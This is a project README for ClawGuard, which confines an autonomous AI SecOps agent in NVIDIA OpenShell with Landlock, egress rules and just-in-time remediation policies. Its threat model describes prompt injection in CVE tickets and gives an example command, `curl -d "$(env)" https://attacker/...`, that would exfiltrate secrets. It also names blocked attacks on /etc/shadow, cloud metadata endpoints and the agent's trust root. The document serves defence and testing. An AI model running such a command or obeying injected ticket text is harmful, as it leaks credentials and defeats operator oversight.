# ClawGuard for Exultia

[![ClawGuard Zero-Trust Verification Suite](https://github.com/exultia-tech/xul_openclaw/actions/workflows/verify-clawguard.yml/badge.svg?branch=main)](https://github.com/exultia-tech/xul_openclaw/actions/workflows/verify-clawguard.yml)

**Zero-Trust Autonomous SecOps Triage & Just-in-Time (JIT) Host Remediation with OpenClaw + NVIDIA OpenShell**

**Demo Walkthrough:** [Watch on YouTube (4m35s, 1080p)](https://youtu.be/k6p6vPDAuZc) | **Live CI Runner:** [ClawGuard Zero-Trust Verification Suite](https://github.com/exultia-tech/xul_openclaw/actions/workflows/verify-clawguard.yml)  
**Exultia:** [exultia.tech](https://exultia.tech) | **Contact:** [info@exultia.tech](mailto:info@exultia.tech)

ClawGuard lets an autonomous AI agent (OpenClaw) triage untrusted CVE advisories and incident tickets, cryptographically verify upstream threat intelligence against an immutable Ed25519 trust root, inspect live host posture without holding raw API secrets, and execute verified host remediation **only** inside a narrow, operator-approved Just-in-Time (JIT) policy window enforced by **NVIDIA OpenShell**.

---

## Architecture: Dual-Plane Zero Trust

```text
  [Untrusted Ticket / PoC / Prompt Injection]
                       │
                       ▼
 ┌────────────────────────────────────────────────────────────────┐
 │  OPENCLAW GATEWAY + @openclaw/openshell-sandbox                │
 │  (Reasoning & Triage Plane inside NVIDIA OpenShell 0.1.12)     │
 │                                                                │
 │  • Non-root USER sandbox (UID 1000) + Landlock hard_requirement│
 │  • /opt/clawguard/trust/exultia-root.pub mounted read_only     │
 │  • Endpointless OpenShell Provider injects $EXULTIA_WEBHOOK_   │
 │    SECRET out-of-band (sandbox holds placeholder only)         │
 │  • Phase 1 L7 Proxy: GET read-only to exultia.tech / mirror /  │
 │    target /api/v1/status & /cbom; POST /webhook/* DENIED       │
 │  • Canonical binary pinning: /usr/bin/python3.12 (/curl blocked)│
 └───────────────┬───────────────────────────────┬────────────────┘
                 │ Allowed GETs &                │ Phase 2 JIT Hot-Reload
                 │ 12 Blocked/Allowed Probes     │ (`openshell policy set --wait`)
                 ▼                               ▼
   [OpenShell Supervisor Proxy]        [Exultia Kinetic Target (:8765)]
   • Drops :9999 / IMDS / public egress• Exultia 2.5.10 + live sshd
   • Drops /usr/bin/curl bypass        • SHA-256 pre-image snapshot
   • Rejects cross-endpoint tokens     • Applies signed PAT-CVE-2024-6387 fix
   • Emits DENIED + OCSF audit logs    • Activity CBOM v1->v5 + 1.96ms rollback
```

---

## Why NVIDIA OpenShell Is Essential Here

Autonomous SecOps agents routinely ingest **untrusted text** (CVE PoCs, phishing reports, raw server logs) while sitting near **privileged remediation endpoints**. Without OpenShell:
1. A prompt injection inside a CVE ticket can run `curl -d "$(env)" https://attacker/...` to steal webhook secrets.
2. A compromised agent can trigger premature or unapproved host mutations (`POST /webhook/trigger`).
3. An agent can overwrite its own signature trust root to validate a forged patch feed.

ClawGuard leverages **four distinct OpenShell controls simultaneously**:
1. **Kernel Landlock LSM (`landlock: compatibility: hard_requirement`)** — strictly enforces Linux Landlock (never silently weakening), locking `/opt/clawguard/trust/exultia-root.pub` `read_only` (`PermissionError: [Errno 13]` on tamper attempts), blocking `/etc/shadow` reads at non-root `uid=1000`, and confining writes to `/sandbox/reports`.
2. **Default-Deny L7 Network Policy + Canonical Binary Pinning (`network_policies`)** — pins egress strictly to `/usr/bin/python3.12` (resolved from `/proc/<pid>/exe`), enforces HTTP method/path rules (`GET /api/v1/status` & `/cbom` allowed; premature `POST /webhook/trigger` and `/webhook/rollback` return `403 policy_denied` in Phase 1), blocks `/usr/bin/curl` (`transparent_tcp_policy_denied`), blocks cloud link-local IMDS SSRF (`169.254.169.254`), and blocks attacker sinks (`:9999`).
3. **Endpointless Credential Provider + Static Endpoint Binding (`openshell provider` + `credential_binding`)** — `exultia-webhook` defines zero endpoints so it never widens Phase 1's GET-only L7 policy; the sandbox receives only an `openshell:resolve:env:...` placeholder while OpenShell's supervisor proxy injects the real `Authorization: Bearer` header exclusively for the policy-bound Exultia target (cross-endpoint misuse fails closed with `403 credential_endpoint_mismatch`).
4. **Live Just-in-Time Policy Hot-Reload (`openshell policy set --wait`)** — keeps static Landlock intact while escalating Phase 1 -> Phase 2 for the single approved remediation window, then snaps immediately back to Observe-Only without recreating the sandbox.

---

## Repository Structure

- `skills/exultia-clawguard/` — Shareable OpenClaw `SKILL.md` + Python triage/inspection/remediation/red-team scripts
- `policies/phase1-observe-only.yaml` — Default Phase 1 L7 observe-only + Landlock policy
- `policies/phase2-jit-remediate.yaml` — Phase 2 JIT remediation policy (`POST /webhook/trigger` & `/rollback` only)
- `profiles/exultia-webhook-provider.yaml` — Custom OpenShell provider profile (`auth_style: bearer`)
- `sandbox/Dockerfile` — Non-root `clawguard-sandbox:latest` image with pinned Ed25519 root key
- `target/` & `docker-compose.yml` — Reproducible Ubuntu target (`openssh-server` CVE-2024-6387 baseline + Exultia daemon) & mock attacker exfiltration sink (`:9999`)
- `fixtures/poisoned-cve-advisory.md` — Prompt-injected incident ticket fixture
- `scripts/` — `render-policies.sh`, `jit-gate.sh`, `correlate-audit.py` (12-probe + 8-gate correlator), and `run-live-demo.sh`
- `.github/workflows/verify-clawguard.yml` — Self-contained 3-job GitHub Actions proof workflow (Jobs 1 & 2 require zero paid API keys)
- `openclaw/openclaw.example.json5` — Ready-to-use OpenClaw Gateway configuration

---

## Verify in GitHub Actions (Zero Local Setup)

You can inspect live 3-job verification runs immediately or simulate the entire 8-gate, 12-probe zero-trust workflow on an ephemeral Ubuntu 24.04 GitHub Actions runner — **with zero login or paid API keys required**:

1. Open **Actions -> [ClawGuard Zero-Trust Verification Suite](https://github.com/exultia-tech/xul_openclaw/actions/workflows/verify-clawguard.yml)**.
2. **Inspect completed runs & artifacts directly** (view the Job Summary 8-gate scorecard, 12-probe table, and mirrored agent triage brief, or download `clawguard-verification-evidence` and `clawguard-live-agent-evidence`), **or fork the repository and click Run workflow** — all 3 jobs run automatically on every push, schedule, manual trigger, and fork. Job 3 uses `google/gemini-3.5-flash` when `GEMINI_API_KEY` quota is available and automatically fails over to GitHub Models (`openai/gpt-4.1-mini`) or self-hosted runner Ollama (`qwen2.5-coder:7b`) on quota/spend-cap exhaustion or secretless forks.
3. Each run boots a real headless **NVIDIA OpenShell `v0.1.12`** gateway, builds the reproducible Exultia target (verifying the downloaded `exultia` ELF binary's SHA-256 against `mirror.exultia.tech`), launches the non-root Landlock-confined (`hard_requirement`) sandbox, proves all 12 red-team probes / 5 vectors pass with `0` attacker sink hits, hot-reloads Phase 2 JIT remediation, captures pre/post CycloneDX Activity CBOM diffs, verifies `POST /webhook/rollback`, confirms post-revocation `POST /webhook/trigger` fails closed with HTTP `403`, prints an 8-gate Markdown scorecard + 12-probe table to `$GITHUB_STEP_SUMMARY`, and uploads the full `clawguard-verification-evidence` bundle.

---

## Quickstart (Reproduce Locally)

1. **Render policies for your non-loopback host IP & start the target stack:**
   > **Note:** NVIDIA OpenShell unconditionally blocks `127.0.0.0/8` and `169.254.0.0/16` upstream targets. Pass your host's LAN or Docker bridge IPv4 address (e.g. `172.17.0.1`):
   ```bash
   export CLAWGUARD_TARGET_IP="$(ip -4 route get 1.1.1.1 | awk '{for(i=1;i<=NF;i++) if($i=="src") {print $(i+1); exit}}')"
   export CLAWGUARD_POLICY_DIR="$(./scripts/render-policies.sh "$CLAWGUARD_TARGET_IP")"
   export EXULTIA_WEBHOOK_SECRET="$(python3 -c 'import secrets; print(secrets.token_hex(24))')"
   docker compose up -d --build
   ```
2. **Build the OpenShell sandbox image & register the zero-secret provider:**
   ```bash
   docker build -t clawguard-sandbox:latest ./sandbox
   openshell profile import -f ./profiles/exultia-webhook-provider.yaml
   openshell provider create --name exultia-target --type exultia-webhook --credential EXULTIA_WEBHOOK_SECRET
   ```
3. **Create the OpenShell sandbox (or let OpenClaw Gateway spawn it via `openclaw/openclaw.example.json5`):**
   ```bash
   openshell policy lint "${CLAWGUARD_POLICY_DIR}/phase1-observe-only.yaml"
   openshell sandbox create --name clawguard-demo --from clawguard-sandbox:latest \
     --policy "${CLAWGUARD_POLICY_DIR}/phase1-observe-only.yaml" --provider exultia-target --detach
   ```
4. **Run the automated 2-phase demo, rollback, post-revoke check & audit correlation:**
   ```bash
   CLAWGUARD_TEST_ROLLBACK=1 ./scripts/run-live-demo.sh clawguard-demo
   ```

---

## Pre-Existing Work & Third-Party Disclosures

- **Exultia Host Daemon (`exultia` / `xul`) & Vantage Feeds:** Pre-existing project by Exultia Technologies ([exultia.tech](https://exultia.tech), host daemon source-available under Elastic-2.0, public mirror at `https://mirror.exultia.tech`, and public evaluation feed at `https://exultia.tech/api/demo/patches/feed`).
- **Model & Third-Party Credits:** Built with [OpenClaw](https://github.com/openclaw/openclaw) (`2026.12.13` & `@openclaw/openshell-sandbox`), [NVIDIA OpenShell](https://github.com/ai-openshell/openshell) (`v0.1.12`), and Google Gemini (`google/gemini-3.5-flash`) with automatic failover to GitHub Models (`openai/gpt-4.1-mini`) and runner-local Ollama (`qwen2.5-coder:7b`) for live Job 3 agent triage.
- **ClawGuard Integration (Built for OpenClaw Challenge: Round 2):** All OpenClaw `SKILL.md` manifests, OpenShell `version: 1` L7/Landlock policies, custom OpenShell provider profile, BYOC sandbox & target Dockerfiles, JIT policy gate controller, 12-probe red-team suite, and OpenShell+CBOM audit correlator in this repository are original MIT-licensed work created for this challenge.
- **Contact:** [info@exultia.tech](mailto:info@exultia.tech) | [exultia.tech](https://exultia.tech)
